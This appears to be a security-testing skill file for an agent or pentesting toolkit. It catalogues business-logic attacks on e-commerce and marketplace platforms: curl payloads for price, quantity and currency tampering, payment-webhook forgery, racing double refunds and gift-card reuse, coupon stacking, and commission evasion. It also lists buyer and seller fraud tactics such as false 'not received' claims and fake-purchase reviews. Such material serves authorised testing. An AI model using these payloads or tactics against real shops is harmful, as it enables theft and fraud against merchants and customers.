---
name: ecommerce-marketplace
aliases: ["ecommerce-marketplace"]
category: archetypes
description: E-commerce and marketplace platform archetype — payment flow manipulation, cart/checkout abuse, inventory exhaustion, coupon/promo logic exploitation, order lifecycle manipulation, and seller/buyer fraud vectors
depends_on: [business-logic-mapper]
---

# E-Commerce & Marketplace Platform Archetype

E-commerce platforms are money machines with a web interface. Every user action maps to a financial transaction, and every parameter between the user and the payment processor is attack surface. Marketplaces add a second dimension — the buyer-seller relationship creates trust boundaries, commission logic, and multi-party transaction flows that don't exist in single-vendor e-commerce.

## The E-Commerce Attack Surface

```
┌──────────────────────────────────────────────────┐
│ Product Catalog                                   │
│ - Price display, variant selection, inventory     │
├──────────────────────────────────────────────────┤
│ Cart & Checkout                                   │
│ - Quantity, price, discounts, shipping, tax       │
├──────────────────────────────────────────────────┤
│ Payment                                           │
│ - Payment method, amount, currency, 3D Secure    │
├──────────────────────────────────────────────────┤
│ Order Lifecycle                                   │
│ - Creation, fulfillment, cancellation, refund     │
├──────────────────────────────────────────────────┤
│ Promotions & Loyalty                              │
│ - Coupons, gift cards, loyalty points, referrals  │
├──────────────────────────────────────────────────┤
│ Marketplace (if applicable)                       │
│ - Seller onboarding, commissions, payouts, fees   │
└──────────────────────────────────────────────────┘
```

## Phase 1: Price & Currency Manipulation

### Price Tampering

The price the user sees and the price charged should be the same. They often aren't:

```bash
# Negative price — do you get paid to "buy"?
curl -X POST https://target.com/api/cart/add \
    -H 'Content-Type: application/json' \
    -d '{"product_id": 42, "price": -100.00, "quantity": 1}'

# Zero price
curl -X POST https://target.com/api/cart/add \
    -d '{"product_id": 42, "price": 0.00, "quantity": 999}'

# Price override in request (even if not in the UI)
curl -X POST https://target.com/api/cart/add \
    -d '{"product_id": 42, "unit_price": 0.01, "quantity": 1}'

# Fractional cent exploitation
curl -X POST https://target.com/api/cart/add \
    -d '{"product_id": 42, "price": 0.0001, "quantity": 10000}'
# 10000 × 0.0001 = 1.00 total, but each item worth 50.00

# Currency switching — pay in a devalued currency
curl -X POST https://target.com/api/cart/add \
    -d '{"product_id": 42, "currency": "VND", "price": 1000}'
# 1000 VND = ~0.04 USD — if price is interpreted as USD after submission
```

### Rounding Exploits

```bash
# "Banker's rounding" vs "always round up" vs "always round down"
# If you can control rounding direction, fractional amounts become profit

# Add items where fractional total rounds down
# 3 items at $0.333 each → $0.999 → rounds to $0.99 (lose 0.9 cents)
# 3 items at $0.334 each → $1.002 → rounds to $1.00 (lose 0.2 cents)
# Now reverse: find item counts where rounding favors you

# Split-then-combine rounding attack
# Buy single item for $10.49 → rounds to $10.49 (no rounding)
# Buy 3 items separately at $3.497 each → each rounds to $3.49 → pay $10.47
# Save 2 cents — scale to 1000 orders/day = $20/day = $7,300/year
```

### Quantity Exploitation

```bash
# Negative quantity — refund instead of charge?
curl -X POST https://target.com/api/cart/add \
    -d '{"product_id": 42, "quantity": -10}'
# Total: -10 × $50 = -$500 — does the "customer" receive $500?

# Overflow quantity — price overflow to zero or negative
curl -X POST https://target.com/api/cart/add \
    -d '{"product_id": 42, "quantity": 9999999999999999}'
# 9999999999999999 × $50 = integer overflow → small or negative total

# Zero quantity but shipping/products still delivered
curl -X POST https://target.com/api/cart/add \
    -d '{"product_id": 42, "quantity": 0}'
# Add to cart with qty 0, checkout — does the order process without charge?
```

## Phase 2: Cart & Checkout Manipulation

### Cart State Manipulation

```bash
# Add item at low price, then change variant to expensive one
curl -X POST https://target.com/api/cart/add \
    -d '{"product_id": 42, "variant_id": "basic", "price": 5.00}'
# Modify cart item to change variant
curl -X PUT https://target.com/api/cart/items/1 \
    -d '{"variant_id": "premium", "price": 5.00}'
# Premium variant normally $50, but price locked at $5 from initial add

# Apply coupon, then remove coupon's qualifying items
# 1. Add items to qualify for "$50 off $200"
# 2. Apply coupon → $50 discount
# 3. Remove some items → cart now $120 with $50 off = $70
# 4. Should be: $120 (below $200 threshold, coupon invalid)

# Quantity swap: add expensive item, checkout with cheap item
# Concurrent modification during checkout
```

### Shipping & Tax Bypass

```bash
# Invalid shipping address that bypasses tax
curl -X POST https://target.com/api/checkout/shipping \
    -d '{"country": "XX", "state": "", "zip": "00000"}'
# Tax calculation fails → tax = $0

# Shipping method price manipulation
curl -X POST https://target.com/api/checkout/shipping \
    -d '{"method": "express", "cost": 0.00}'

# Pickup/delivery toggle — pickup may skip tax
curl -X PUT https://target.com/api/checkout \
    -d '{"delivery_type": "pickup"}'
# If pickup skips address validation → skip tax calculation

# International shipping bypass — ship to tax-free jurisdiction
curl -X POST https://target.com/api/checkout/shipping \
    -d '{"country": "AQ", "address": "McMurdo Station"}'
# Antarctica, international waters, military bases
```

### Multi-Currency Exploitation

```bash
# Round-trip currency arbitrage
# 1. Set currency to EUR → see price €100
# 2. Switch to USD at checkout → $108 (EUR→USD rate)
# 3. But actual €100 = $112 → pay $108 for $112 of goods
# If refundable: buy in one currency, refund in another

# Currency precision exploitation
# JPY has no decimal places — $10.99 → ¥1,650 → convert back → $10.92
# Repeat for each item, aggregate profit
```

## Phase 3: Payment Gateway Attacks

### Amount Tampering

```bash
# Modify the amount before it reaches the payment processor
# Intercept POST to /checkout/process
# Change {"amount": 100.00} → {"amount": 0.01}
# If payment processes 0.01 but order records 100.00 → order fulfilled

# Add parameters the payment processor ignores
curl -X POST https://target.com/api/checkout/process \
    -d '{"amount": 0.01, "original_amount": 100.00, "payment_method": "card_xxx"}'

# Test: Does the payment gateway callback (webhook) include the amount?
# If it does and the app trusts it:
# 1. Pay $0.01 via modified request
# 2. Payment gateway calls back with $0.01 amount
# 3. App records $0.01 payment for a $100 order
# 4. Order still marked as "paid"
```

### Payment Method Switching

```bash
# Switch payment method mid-checkout
# 1. Select "credit card" → validated, card charged
# 2. Switch to "invoice" before final confirmation
# 3. Invoice marked paid because card validation passed

# Test: Add prepaid card, switch to post-pay
curl -X POST https://target.com/api/checkout/payment \
    -d '{"method": "credit_card", "token": "tok_prepaid_zero_balance"}'
# Gateway validates card (valid number, zero balance)
curl -X PUT https://target.com/api/checkout/payment \
    -d '{"method": "invoice"}'
# Invoice method skips charge, but "payment validated" flag stays
```

### Callback / Webhook Forgery

```bash
# If the app trusts payment gateway callbacks without signature verification:
curl -X POST https://target.com/api/payments/callback \
    -H 'Content-Type: application/json' \
    -d '{
        "transaction_id": "txn_target_order_123",
        "status": "completed",
        "amount": 0.01
    }'

# Test: Does the callback endpoint verify:
# - IP whitelist (payment gateway IPs only)?
# - HMAC signature?
# - TLS client certificate?
# - Callback timestamp (anti-replay)?
# If any missing → forgeable
```

## Phase 4: Order Lifecycle Manipulation

### Order State Machine Attacks

```
Order states: PENDING → CONFIRMED → PROCESSING → SHIPPED → DELIVERED
              ↓          ↓           ↓           ↓
          CANCELLED   CANCELLED   CANCELLED   RETURNED → REFUNDED
```

```bash
# Illegal state transitions
curl -X PUT https://target.com/api/orders/123/status \
    -d '{"status": "delivered"}'
# Order #123 is still PENDING — can we jump to DELIVERED?

# Cancel after shipping
curl -X PUT https://target.com/api/orders/123/cancel
# Order #123 is SHIPPED — can we cancel and get refund while item is in transit?

# Return without purchase
curl -X POST https://target.com/api/returns \
    -d '{"order_id": 999, "items": [{"product_id": 42, "quantity": 1}]}'
# Order #999 doesn't exist or belongs to another user
```

### Refund Exploitation

```bash
# Double refund — refund the same item twice
curl -X POST https://target.com/api/orders/123/refund \
    -d '{"items": [{"id": 1, "reason": "defective"}]}' &
curl -X POST https://target.com/api/orders/123/refund \
    -d '{"items": [{"id": 1, "reason": "not received"}]}' &
wait

# Refund more than paid
curl -X POST https://target.com/api/orders/123/refund \
    -d '{"amount": 999.99, "reason": "price difference"}'
# Order total was $50, refund request $999.99

# Partial refund that totals more than original
# Order: $100, Refund 1: $60, Refund 2: $60 → total refunded: $120
```

### Fulfillment Bypass

```bash
# Digital goods: download without payment
# 1. Initiate checkout for digital product
# 2. Intercept the download URL from the order confirmation page
# 3. Abandon payment
# 4. Download URL still works (not tied to payment confirmation)

# Subscription state manipulation
curl -X PUT https://target.com/api/subscriptions/123 \
    -d '{"plan": "premium", "status": "active", "payment_method": null}'
# Premium plan activated without payment method
```

## Phase 5: Coupon & Promotion Abuse

### Coupon Logic Exploitation

```bash
# Stack incompatible coupons
curl -X POST https://target.com/api/cart/coupons \
    -d '{"codes": ["SAVE20", "WELCOME10", "FREESHIP", "VIP50"]}'
# Each coupon valid individually — are they valid together?

# Apply %-off then $-off — order matters
# Cart: $100
# Apply 50% off → $50
# Apply $30 off → $20
# vs.
# Apply $30 off → $70
# Apply 50% off → $35
# → Different totals based on order! Test both.

# Coupon for fixed amount > cart total
# Cart: $10, Coupon: $20 off → total: -$10
# Does the system credit $10? Issue a gift card? Error?

# Coupon minimum threshold bypass
# "Save $50 on orders over $200"
# 1. Add $200 of items → apply coupon → $150
# 2. Remove $100 of items → cart $100, discount $50 → pay $50 for $100
# Should recalculate: $100 < $200 threshold, coupon invalid
```

### Referral & Loyalty Fraud

```bash
# Self-referral loop
# 1. Create account A
# 2. Get referral code from A
# 3. Create account B using A's code → A gets $10 credit
# 4. Get referral code from B
# 5. Create account C using B's code → B gets $10 credit
# ... repeat infinitely

# Loyalty point manipulation
curl -X PUT https://target.com/api/users/123/points \
    -d '{"points": 999999}'

# Point redemption + refund
# 1. Buy item with points ($100 worth of points)
# 2. Return item → refund $100 to credit card (not points)
# 3. Points spent, cash refunded → profit
```

### Gift Card Exploitation

```bash
# Gift card balance manipulation
curl -X PUT https://target.com/api/giftcards/ABC123 \
    -d '{"balance": 999.99}'

# Multiple use of same gift card
# Race two checkouts using the same gift card simultaneously
curl -X POST https://target.com/api/checkout \
    -d '{"cart_id": 1, "gift_card": "ABC123"}' &
curl -X POST https://target.com/api/checkout \
    -d '{"cart_id": 2, "gift_card": "ABC123"}' &
wait
# Both complete? Gift card used twice? (balance check race)

# Infinite gift card generation
# "Buy $100 gift card, get $20 bonus card"
# 1. Buy $100 gift card → get $120 total value
# 2. Use $120 to buy another gift card → get $20 bonus → $140 total
# 3. Repeat
```

## Phase 6: Marketplace-Specific Attacks

### Seller Fraud Vectors

```bash
# Commission bypass — seller marks order as "cancelled" but ships anyway
# Platform charges commission on completed orders, not cancelled ones

# Fake sale for review manipulation
# Seller buys own product at minimum price → verified purchase review

# Listing manipulation
curl -X PUT https://target.com/api/seller/listings/123 \
    -d '{"price": 0.01, "category": "premium", "featured": true}'

# Seller-to-seller attacks
# Order from competitor, claim "not as described" → chargeback + keep item
```

### Buyer Fraud Vectors

```bash
# Item-not-received claim on delivered items (signature not required)
# Item-not-as-described claim to force return with seller paying shipping
# Switch return — buy new item, return broken one

# Multi-account coupon farming
# Each new account gets $10 welcome credit
# Automation: create account, buy $10 item, repeat
```

### Commission & Fee Manipulation

```bash
# Order total manipulation to reduce commission
# Commission: 10% of order total
# 1. List item for $1 + $99 shipping
# 2. Commission: $0.10 (10% of $1)
# 3. Seller receives $99 shipping (no commission on shipping)

# Cross-border fee avoidance
# Seller in US, buyer in US, but list item in low-commission category/country
```

## Testing Methodology

### Catalog & Pricing
- [ ] Price override in API requests
- [ ] Negative/zero prices
- [ ] Quantity overflow/underflow
- [ ] Currency switching and rounding
- [ ] Variant price manipulation (cheap variant → expensive variant)

### Cart & Checkout
- [ ] Cart state manipulation during checkout
- [ ] Coupon stacking and ordering
- [ ] Shipping/tax bypass via address manipulation
- [ ] Payment amount tampering
- [ ] Payment method switching mid-checkout

### Payment Gateway
- [ ] Callback/webhook forgery
- [ ] Amount parameter in separate payment request
- [ ] Payment gateway response manipulation
- [ ] 3D Secure / SCA bypass

### Order & Fulfillment
- [ ] Order state machine illegal transitions
- [ ] Cancel after shipping
- [ ] Double refund
- [ ] Refund amount exceeding payment
- [ ] Digital goods delivery before payment confirmation

### Promotions & Loyalty
- [ ] Coupon threshold bypass
- [ ] Coupon stacking
- [ ] Self-referral loops
- [ ] Loyalty point manipulation
- [ ] Gift card balance tampering
- [ ] Promotion eligibility bypass

### Marketplace
- [ ] Commission bypass
- [ ] Seller impersonation
- [ ] Cross-account access to seller tools
- [ ] Review manipulation
- [ ] Payout manipulation

## Validation

- **Price paid ≠ price displayed**: Checkout completed at attacker's price, not listed price
- **Free order fulfilled**: Order placed at $0, shipped/delivered
- **Double refund**: Same order refunded multiple times
- **Coupon abused**: Discount applied in unintended way
- **Commission bypassed**: Seller received full amount, platform received no commission

## Pro Tips

1. The `/checkout/process` or `/checkout/confirm` endpoint is the most security-critical — it's where the amount leaves the app and goes to the payment processor
2. Negative values in any financial parameter (price, quantity, shipping, tax) are the universal e-commerce bug — test negative everywhere
3. Payment callbacks/webhooks are the #1 trust boundary bypass — forge them if the app doesn't verify signatures
4. Coupon ordering matters — `%` off then `$` off produces a different total than `$` off then `%` off
5. The refund endpoint often has weaker validation than the purchase endpoint — test refunds on orders that haven't shipped
6. Digital goods delivery URLs are frequently unauthenticated, unexpired, and not tied to payment confirmation
7. Multi-currency rounding is an actuarial exploit — aggregate fractional-cent profits across millions of transactions
8. Marketplace commission is always calculated on some definition of "order total" — find the narrowest definition and shift money there
